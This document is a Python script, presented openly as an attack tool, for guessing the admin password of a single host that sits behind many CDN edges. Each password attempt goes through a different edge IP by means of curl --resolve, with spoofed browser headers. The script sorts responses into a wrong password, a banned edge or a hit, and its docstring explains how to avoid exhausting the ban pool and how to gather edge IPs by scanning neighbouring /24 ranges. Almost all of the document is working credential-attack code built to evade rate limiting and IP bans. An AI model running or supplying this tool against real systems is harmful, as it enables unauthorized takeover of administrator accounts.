#!/usr/bin/env python3
"""Fused screen + attack against one host fronted by many CDN edges.

Screening an edge costs a real origin request, and a CDN's thousands of edges collapse
onto a small shared backsource pool, so a wide sweep run purely to build a "clean list"
can zero the pool and close the front you just found. This script therefore pairs each
candidate credential with a previously unused edge and classifies from the response:

    400 + app's own bad-credential text  -> edge was clean, password wrong
    403 + an echoed ban IP               -> edge burned, zero credential information
    200                                  -> hit

Usage:
  python3 edge_once_cred.py --domain web.example.com \
      --login-path /api/admin/auth/login --username admin \
      --candidates cands.txt --edges edges.txt [--workers 8] [--timeout 8]

edges.txt: one IP per line, from `dig +short <domain> A` plus a scan of the
           provider's neighbouring /24s.
cands.txt: one password per line; the run stops on the first 200.
"""
import argparse
import json
import re
import subprocess
from concurrent.futures import ThreadPoolExecutor

def headers(origin):
    h = ['-H', 'Accept: application/json', '-H', 'Content-Type: application/json',
         '-H', 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0']
    if origin:
        h += ['-H', 'Origin: ' + origin, '-H', 'Referer: ' + origin + '/']
    return h


def shot(domain, path, edge, user, pw, timeout, origin):
    body = json.dumps({'username': user, 'password': pw})
    try:
        out = subprocess.run(
            ['curl', '-s', '--max-time', str(timeout),
             '--resolve', '%s:443:%s' % (domain, edge),
             'https://%s%s' % (domain, path)] + headers(origin) + ['-d', body],
            capture_output=True, text=True, timeout=timeout + 5).stdout
    except Exception:
        return edge, pw, None, 'timeout', ''
    m = re.search(r'"(?:status_code|code)":(\d+)', out)
    code = int(m.group(1)) if m else None
    msg = ''
    mm = re.search(r'"message":"([^"]{0,90})"', out)
    if mm:
        try:
            msg = json.loads('"' + mm.group(1) + '"')
        except Exception:
            msg = mm.group(1)
    return edge, pw, code, msg, out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--domain', required=True)
    ap.add_argument('--login-path', default='/api/admin/auth/login')
    ap.add_argument('--username', required=True)
    ap.add_argument('--candidates', required=True)
    ap.add_argument('--edges', required=True)
    ap.add_argument('--workers', type=int, default=8,
                    help='keep low; each worker burns a different backsource IP')
    ap.add_argument('--timeout', type=int, default=8)
    ap.add_argument('--origin', default='',
                    help='browser Origin/Referer to send, e.g. https://www.example.com')
    a = ap.parse_args()

    cands = [l.strip() for l in open(a.candidates) if l.strip()]
    edges = [l.strip() for l in open(a.edges) if l.strip()]
    print('candidates=%d edges=%d' % (len(cands), len(edges)), flush=True)

    jobs = [(edges[i % len(edges)], pw) for i, pw in enumerate(cands)]
    clean = blocked = 0
    with ThreadPoolExecutor(a.workers) as ex:
        for edge, pw, code, msg, out in ex.map(
                lambda j: shot(a.domain, a.login_path, j[0], a.username, j[1], a.timeout, a.origin),
                jobs):
            if code == 200:
                print('\nHIT %s / %s via %s' % (a.username, pw, edge))
                print(out[:400])
                return
            if code == 400:
                clean += 1
                print('%-16s %-26s 400 wrong' % (edge, pw[:26]))
            elif code == 403:
                blocked += 1
            else:
                print('%-16s %-26s %s %s' % (edge, pw[:26], code, str(msg)[:40]))
    print('\nno hit. clean=%d blocked=%d' % (clean, blocked))
    print('pool exhaustion ratio: %.0f%% of shots never reached the password layer'
          % (100.0 * blocked / max(1, clean + blocked)))


if __name__ == '__main__':
    main()
